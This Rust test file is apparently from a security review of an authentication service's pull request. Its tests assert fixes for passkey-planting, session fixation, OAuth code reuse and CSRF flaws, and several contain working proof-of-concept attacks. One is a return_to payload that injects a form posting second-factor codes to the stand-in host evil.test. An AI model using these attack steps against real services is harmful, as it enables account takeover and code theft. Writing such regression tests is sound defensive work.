//! GANT-31 security review of willothy/carrack#36: each test asserts the
//! secure behaviour and fails on the reviewed branch (b4412121).

mod support;

use base64::{Engine, engine::general_purpose::URL_SAFE_NO_PAD as B64};
use p256::ecdsa::{Signature, SigningKey, signature::Signer};
use reqwest::{Client, Method, StatusCode};
use serde_json::{Value, json};
use sha2::{Digest, Sha256};
use sqlx::PgPool;
use support::{Browser, TestCloud, pkce, query};
use totp_rs::{Builder, Secret, Totp};

fn totp(secret: &str) -> Totp {
    Builder::new().with_secret(Secret::try_from_base32(secret).unwrap()).build_noncompliant()
}

fn code(totp: &Totp, steps: i64) -> String {
    totp.generate((chrono::Utc::now().timestamp() + steps * 30) as u64).to_string()
}

async fn enroll(cloud: &TestCloud, token: &str) -> (Totp, Vec<String>) {
    let (status, setup) = cloud.api(Method::POST, "/v1/me/two-factor/totp", token, None).await;
    assert_eq!(status, StatusCode::OK, "{setup}");
    let app = totp(setup["secret"].as_str().unwrap());
    let (status, body) =
        cloud.api(Method::POST, "/v1/me/two-factor/totp/confirm", token, Some(json!({ "code": code(&app, 0) }))).await;
    assert_eq!(status, StatusCode::OK, "{body}");
    let codes = body["recovery_codes"].as_array().unwrap().iter().map(|c| c.as_str().unwrap().to_owned()).collect();
    (app, codes)
}

/// An account with an authenticator app, and a browser that passed it.
async fn signed_in_with_totp(cloud: &TestCloud, email: &str) -> (Browser, String, Totp, Vec<String>) {
    let mut browser = Browser::new();
    cloud.sign_in_by_email(&mut browser, email).await;
    let token = cloud.dashboard_token(&mut browser).await;
    let (app, recovery) = enroll(cloud, &token).await;
    let passed = browser
        .post_form(&format!("{}/login/two-factor", cloud.url), &[("code", &code(&app, 1)), ("return_to", "/")])
        .await;
    assert_eq!(passed.status(), StatusCode::SEE_OTHER);
    (browser, token, app, recovery)
}

/// A JSON POST from the cloud's own page (what its scripts send).
async fn post_json(cloud: &TestCloud, browser: &Browser, path: &str, body: Value) -> (StatusCode, Value) {
    let response = Client::new()
        .post(format!("{}{path}", cloud.url))
        .header("origin", &cloud.url)
        .header("cookie", format!("carrack_cloud={}", browser.cookie.as_deref().unwrap()))
        .json(&body)
        .send()
        .await
        .unwrap();
    let status = response.status();
    (status, response.json().await.unwrap_or(Value::Null))
}

// --- A software passkey: ES256, "none" attestation. ---

fn cbor_head(major: u8, len: usize) -> Vec<u8> {
    let major = major << 5;
    match len {
        0..=23 => vec![major | len as u8],
        24..=255 => vec![major | 24, len as u8],
        _ => vec![major | 25, (len >> 8) as u8, len as u8],
    }
}

fn cbor_bytes(bytes: &[u8]) -> Vec<u8> {
    [cbor_head(2, bytes.len()), bytes.to_vec()].concat()
}

fn cbor_text(text: &str) -> Vec<u8> {
    [cbor_head(3, text.len()), text.as_bytes().to_vec()].concat()
}

struct SoftKey {
    key: SigningKey,
    id: Vec<u8>,
    rp_hash: [u8; 32],
    origin: String,
}

impl SoftKey {
    fn new(cloud: &TestCloud, seed: u8) -> Self {
        Self {
            key: SigningKey::from_slice(&[seed; 32]).unwrap(),
            id: vec![seed; 16],
            rp_hash: Sha256::digest(b"localhost").into(),
            origin: cloud.url.clone(),
        }
    }

    fn client_data(&self, kind: &str, options: &Value) -> Vec<u8> {
        let challenge = options["publicKey"]["challenge"].as_str().unwrap();
        serde_json::to_vec(
            &json!({ "type": kind, "challenge": challenge, "origin": self.origin, "crossOrigin": false }),
        )
        .unwrap()
    }

    /// `navigator.credentials.create`.
    fn create(&self, options: &Value) -> Value {
        let point = self.key.verifying_key().to_sec1_point(false);
        let point = point.as_bytes();
        let cose = [
            cbor_head(5, 5),
            vec![0x01, 0x02],
            vec![0x03, 0x26],
            vec![0x20, 0x01],
            vec![0x21],
            cbor_bytes(&point[1..33]),
            vec![0x22],
            cbor_bytes(&point[33..65]),
        ]
        .concat();
        let auth_data = [
            self.rp_hash.to_vec(),
            vec![0x45],
            vec![0; 4],
            vec![0; 16],
            vec![0, self.id.len() as u8],
            self.id.clone(),
            cose,
        ]
        .concat();
        let attestation = [
            cbor_head(5, 3),
            cbor_text("fmt"),
            cbor_text("none"),
            cbor_text("attStmt"),
            cbor_head(5, 0),
            cbor_text("authData"),
            cbor_bytes(&auth_data),
        ]
        .concat();
        json!({
            "id": B64.encode(&self.id), "rawId": B64.encode(&self.id), "type": "public-key", "extensions": {},
            "response": {
                "attestationObject": B64.encode(attestation),
                "clientDataJSON": B64.encode(self.client_data("webauthn.create", options)),
            },
        })
    }

    /// `navigator.credentials.get`.
    fn get(&self, options: &Value, counter: u32) -> Value {
        let client_data = self.client_data("webauthn.get", options);
        let auth_data = [self.rp_hash.to_vec(), vec![0x05], counter.to_be_bytes().to_vec()].concat();
        let signed = [auth_data.clone(), Sha256::digest(&client_data).to_vec()].concat();
        let signature: Signature = self.key.sign(&signed);
        json!({
            "id": B64.encode(&self.id), "rawId": B64.encode(&self.id), "type": "public-key", "extensions": {},
            "response": {
                "authenticatorData": B64.encode(auth_data),
                "clientDataJSON": B64.encode(client_data),
                "signature": B64.encode(signature.to_der().as_bytes()),
                "userHandle": null,
            },
        })
    }
}

/// Registers `key` with the browser's session, confirming with `code` when
/// given; returns the finish status.
async fn add_passkey(cloud: &TestCloud, browser: &Browser, key: &SoftKey, code: Option<&str>) -> (StatusCode, Value) {
    let (status, started) =
        post_json(cloud, browser, "/account/passkeys/start", json!({ "name": "attacker", "code": code })).await;
    if status != StatusCode::OK {
        return (status, started);
    }
    let credential = key.create(&started["options"]);
    post_json(
        cloud,
        browser,
        "/account/passkeys/finish",
        json!({ "handle": started["handle"], "credential": credential }),
    )
    .await
}

fn passkey_cloud() -> support::Options {
    support::Options { localhost: true, ..Default::default() }
}

/// F1. Adding a passkey on an account with two-factor authentication must
/// ask for a current code, like every other factor change. Today a session
/// alone (a stolen cookie, a company-SSO sign-in that skipped the factor)
/// registers its own passkey, which then passes the second factor for good.
#[tokio::test]
async fn adding_a_passkey_needs_a_current_code() {
    let Some(cloud) = support::cloud(passkey_cloud()).await else { return };
    let (hijacked, token, _, _) = signed_in_with_totp(&cloud, "victim@example.com").await;
    let (status, body) = cloud.api(Method::POST, "/v1/me/two-factor/totp", &token, None).await;
    assert_eq!((status, body["error"]["code"].as_str()), (StatusCode::FORBIDDEN, Some("two_factor_required")));

    let attacker_key = SoftKey::new(&cloud, 9);
    let (status, body) = add_passkey(&cloud, &hijacked, &attacker_key, None).await;
    let registered = status == StatusCode::OK;
    if registered {
        // The planted passkey is a working second factor: a later
        // first-factor sign-in passes with it, no code involved.
        let mut later = Browser::new();
        cloud.sign_in_by_email(&mut later, "victim@example.com").await;
        let (_, started) = post_json(&cloud, &later, "/login/two-factor/passkey/start", json!({})).await;
        let credential = attacker_key.get(&started["options"], 1);
        let (status, done) = post_json(
            &cloud,
            &later,
            "/login/two-factor/passkey/finish",
            json!({ "handle": started["handle"], "return_to": "/", "credential": credential }),
        )
        .await;
        assert_eq!(status, StatusCode::OK, "{done}");
        assert_eq!(later.get(&format!("{}/v1/me", cloud.url)).await.status(), StatusCode::OK);
        eprintln!("PoC: planted passkey registered without a code and passed a later sign-in's second factor");
    }
    assert!(!registered, "a passkey was added without a current code: {body}");
}

/// F2. `return_to` goes into the second-factor page's script through
/// `serde_json::to_string`, which leaves `</script>` alone: anything after it
/// is markup on the cloud's origin. CSP stops injected scripts, but
/// `form-action 'self' https: http:` lets an injected form post the code to
/// another site.
#[tokio::test]
async fn the_second_factor_page_does_not_echo_markup_from_return_to() {
    let Some(cloud) = support::cloud(passkey_cloud()).await else { return };
    let (browser, _, _, recovery) = signed_in_with_totp(&cloud, "pat@example.com").await;
    let (status, body) = add_passkey(&cloud, &browser, &SoftKey::new(&cloud, 3), Some(&recovery[0])).await;
    assert_eq!(status, StatusCode::OK, "{body}");

    let mut pending = Browser::new();
    cloud.sign_in_by_email(&mut pending, "pat@example.com").await;
    let payload = "/</script><form action=https://evil.test/steal method=post><input name=code><button>Verify</button></form><script>";
    let encoded: String = url::form_urlencoded::byte_serialize(payload.as_bytes()).collect();
    let page = pending.get(&format!("{}/login/two-factor?return_to={encoded}", cloud.url)).await;
    let csp = page.headers()["content-security-policy"].to_str().unwrap().to_owned();
    let body = page.text().await.unwrap();
    if let Ok(path) = std::env::var("GANT31_DUMP") {
        std::fs::write(path, format!("{csp}\n{body}")).unwrap();
    }
    assert!(csp.contains("form-action 'self';"), "forms may post only to the cloud: {csp}");
    assert!(!body.contains("</script><form action=https://evil.test/steal"), "markup injected into the page");
}

/// F8. Turning email-link sign-in back on is a sign-in method change and
/// must need a current code (the module docs say so); it needs nothing, so
/// a stolen `cloud` token undoes the person turning it off.
#[tokio::test]
async fn turning_email_sign_in_back_on_needs_a_current_code() {
    let Some(cloud) = support::cloud(Default::default()).await else { return };
    let (_, token, _, recovery) = signed_in_with_totp(&cloud, "quinn@example.com").await;
    let (_, security) = cloud.api(Method::GET, "/v1/me/security", &token, None).await;
    let db = PgPool::connect(&cloud.db_url()).await.unwrap();
    sqlx::query("INSERT INTO identities (provider, subject, user_id, email, created_at) VALUES ('github', '7', $1, 'quinn@example.com', now())")
        .bind(security["user"]["id"].as_str().unwrap())
        .execute(&db)
        .await
        .unwrap();
    let (status, _) =
        cloud.api(Method::DELETE, "/v1/me/identities/email", &token, Some(json!({ "code": recovery[0] }))).await;
    assert_eq!(status, StatusCode::NO_CONTENT);

    let (status, body) = cloud.api(Method::POST, "/v1/me/identities/email", &token, None).await;
    assert_eq!(status, StatusCode::FORBIDDEN, "email sign-in came back without a code: {body}");
}

/// F4. An authorization code issued to a session must die with it. Signing
/// a session out revokes the tokens it issued, but a code it got just
/// before (60 s) still redeems afterwards, for a live 12-hour `cloud` token
/// tied to the revoked session.
#[tokio::test]
async fn a_code_from_a_revoked_session_does_not_redeem() {
    let Some(cloud) = support::cloud(Default::default()).await else { return };
    let mut laptop = Browser::new();
    cloud.sign_in_by_email(&mut laptop, "rae@example.com").await;
    let mut stolen = Browser::new();
    cloud.sign_in_by_email(&mut stolen, "rae@example.com").await;
    let token = cloud.dashboard_token(&mut laptop).await;

    let (verifier, challenge) = pkce();
    let redirect = "http://localhost:3000/cloud/callback";
    let url = format!(
        "{}/oauth/authorize?response_type=code&client_id=carrack-dashboard&redirect_uri={redirect}&scope=cloud&state=s&code_challenge={challenge}&code_challenge_method=S256",
        cloud.url
    );
    let code = query(&stolen.follow(&url, redirect).await, "code").unwrap();

    let (status, body) = cloud.api(Method::POST, "/v1/me/sessions/revoke-others", &token, None).await;
    assert_eq!((status, body["revoked"].as_i64()), (StatusCode::OK, Some(1)));
    let response = cloud
        .http
        .post(format!("{}/oauth/token", cloud.url))
        .form(&[
            ("grant_type", "authorization_code"),
            ("code", &code),
            ("redirect_uri", redirect),
            ("client_id", "carrack-dashboard"),
            ("code_verifier", &verifier),
        ])
        .send()
        .await
        .unwrap();
    let status = response.status();
    let body: Value = response.json().await.unwrap();
    if let Some(access) = body["access_token"].as_str() {
        let (me, _) = cloud.api(Method::GET, "/v1/me", access, None).await;
        assert_ne!(me, StatusCode::OK, "a token from a signed-out session works");
    }
    assert_eq!(status, StatusCode::BAD_REQUEST, "{body}");
}

/// F9. A first factor alone must not change the account. Signing in with a
/// new GitHub account whose verified email matches links that identity to
/// the account before the second factor is asked, and the link stays when
/// the sign-in is abandoned.
#[tokio::test]
async fn a_first_factor_alone_links_no_identity() {
    let (github, base) = support::FakeGitHub::start().await;
    let config = carrack_cloud::GitHub {
        client_id: "gh-client".into(),
        client_secret: "gh-secret".into(),
        url: base.parse().unwrap(),
        api_url: format!("{base}/api/").parse().unwrap(),
    };
    let Some(cloud) = support::cloud(support::Options { github: Some(config), ..Default::default() }).await else {
        return;
    };
    let (_, token, _, _) = signed_in_with_totp(&cloud, "sam@example.com").await;
    github.set(66, "mallory", json!([{ "email": "sam@example.com", "primary": true, "verified": true }]));
    let mut attacker = Browser::new();
    let page = attacker.follow_to_page(&format!("{}/login/github", cloud.url)).await;
    assert!(page.text().await.unwrap().contains("Two-factor authentication"), "the second step is asked");

    let (_, security) = cloud.api(Method::GET, "/v1/me/security", &token, None).await;
    let providers: Vec<&str> =
        security["identities"].as_array().unwrap().iter().map(|i| i["provider"].as_str().unwrap()).collect();
    assert_eq!(providers, ["email"], "GitHub was linked before the second factor");
}

/// F6. Passing the second factor must issue a new session secret. The
/// pending session's cookie value carries over unchanged, so a value fixed
/// into the victim's browser while it was pending (cookie tossing from a
/// sibling subdomain: the cookie has no `__Host-` prefix) becomes a full
/// session the attacker already knows once the victim types their code.
#[tokio::test]
async fn passing_the_second_factor_rotates_the_session() {
    let Some(cloud) = support::cloud(Default::default()).await else { return };
    let (_, _, _, recovery) = signed_in_with_totp(&cloud, "uma@example.com").await;
    let mut attacker = Browser::new();
    cloud.sign_in_by_email(&mut attacker, "uma@example.com").await;
    let fixed = attacker.cookie.clone().unwrap();

    let mut victim = Browser::new();
    victim.cookie = Some(fixed.clone());
    let passed = victim
        .post_form(&format!("{}/login/two-factor", cloud.url), &[("code", &recovery[0]), ("return_to", "/")])
        .await;
    assert_eq!(passed.status(), StatusCode::SEE_OTHER);
    let still_works = attacker.get(&format!("{}/v1/me", cloud.url)).await.status();
    assert_ne!(still_works, StatusCode::OK, "the fixed cookie value is now a signed-in session");
    assert_ne!(victim.cookie.as_deref(), Some(fixed.as_str()), "the session secret did not change");
}

/// F10. A cookie-carrying write with neither `Origin` nor `Sec-Fetch-Site`
/// is accepted as same-origin. Browsers that send neither on form posts
/// (pre-2019 Firefox, IE11) leave only SameSite=Lax in the way.
#[tokio::test]
async fn cookie_writes_without_origin_or_fetch_metadata_are_refused() {
    let Some(cloud) = support::cloud(Default::default()).await else { return };
    let mut browser = Browser::new();
    cloud.sign_in_by_email(&mut browser, "tia@example.com").await;
    let response = Client::new()
        .post(format!("{}/v1/me/sessions/revoke-others", cloud.url))
        .header("cookie", format!("carrack_cloud={}", browser.cookie.as_deref().unwrap()))
        .send()
        .await
        .unwrap();
    assert_eq!(response.status(), StatusCode::FORBIDDEN);
}

/// A passkey registration started before two-factor authentication was
/// turned on does not finish after it, when adding a key needs a current
/// second factor.
#[tokio::test]
async fn a_passkey_ceremony_from_before_two_factor_does_not_finish_after() {
    let Some(cloud) = support::cloud(passkey_cloud()).await else { return };
    let mut browser = Browser::new();
    cloud.sign_in_by_email(&mut browser, "val@example.com").await;
    let token = cloud.dashboard_token(&mut browser).await;
    let (status, started) = post_json(&cloud, &browser, "/account/passkeys/start", json!({ "name": "early" })).await;
    assert_eq!(status, StatusCode::OK, "{started}");

    let (app, _) = enroll(&cloud, &token).await;
    let passed = browser
        .post_form(&format!("{}/login/two-factor", cloud.url), &[("code", &code(&app, 1)), ("return_to", "/")])
        .await;
    assert_eq!(passed.status(), StatusCode::SEE_OTHER);
    let credential = SoftKey::new(&cloud, 5).create(&started["options"]);
    let (status, body) = post_json(
        &cloud,
        &browser,
        "/account/passkeys/finish",
        json!({ "handle": started["handle"], "credential": credential }),
    )
    .await;
    assert_eq!(status, StatusCode::FORBIDDEN, "{body}");
}

/// Recovery codes are stored as digests keyed with the encryption key, so a
/// database leak alone cannot brute-force their ~50 bits; codes stored as
/// plain SHA-256 before still work.
#[tokio::test]
async fn recovery_codes_are_stored_as_keyed_digests() {
    let Some(cloud) = support::cloud(Default::default()).await else { return };
    let (_, token, _, recovery) = signed_in_with_totp(&cloud, "wes@example.com").await;
    let db = PgPool::connect(&cloud.db_url()).await.unwrap();
    let (_, security) = cloud.api(Method::GET, "/v1/me/security", &token, None).await;
    let user_id = security["user"]["id"].as_str().unwrap().to_owned();
    let stored: Vec<String> = sqlx::query_scalar("SELECT code_hash FROM recovery_codes WHERE user_id = $1")
        .bind(&user_id)
        .fetch_all(&db)
        .await
        .unwrap();
    assert_eq!(stored.len(), 10);
    for code in &recovery {
        let plain = hex::encode(Sha256::digest(code.replace('-', "").as_bytes()));
        assert!(!stored.contains(&plain), "{code} is stored as a plain hash");
    }

    let legacy = "legacycode";
    sqlx::query("INSERT INTO recovery_codes (user_id, code_hash, created_at) VALUES ($1, $2, now())")
        .bind(&user_id)
        .bind(hex::encode(Sha256::digest(legacy.as_bytes())))
        .execute(&db)
        .await
        .unwrap();
    let mut browser = Browser::new();
    cloud.sign_in_by_email(&mut browser, "wes@example.com").await;
    let passed = browser
        .post_form(&format!("{}/login/two-factor", cloud.url), &[("code", "legac-ycode"), ("return_to", "/")])
        .await;
    assert_eq!(passed.status(), StatusCode::SEE_OTHER);
}
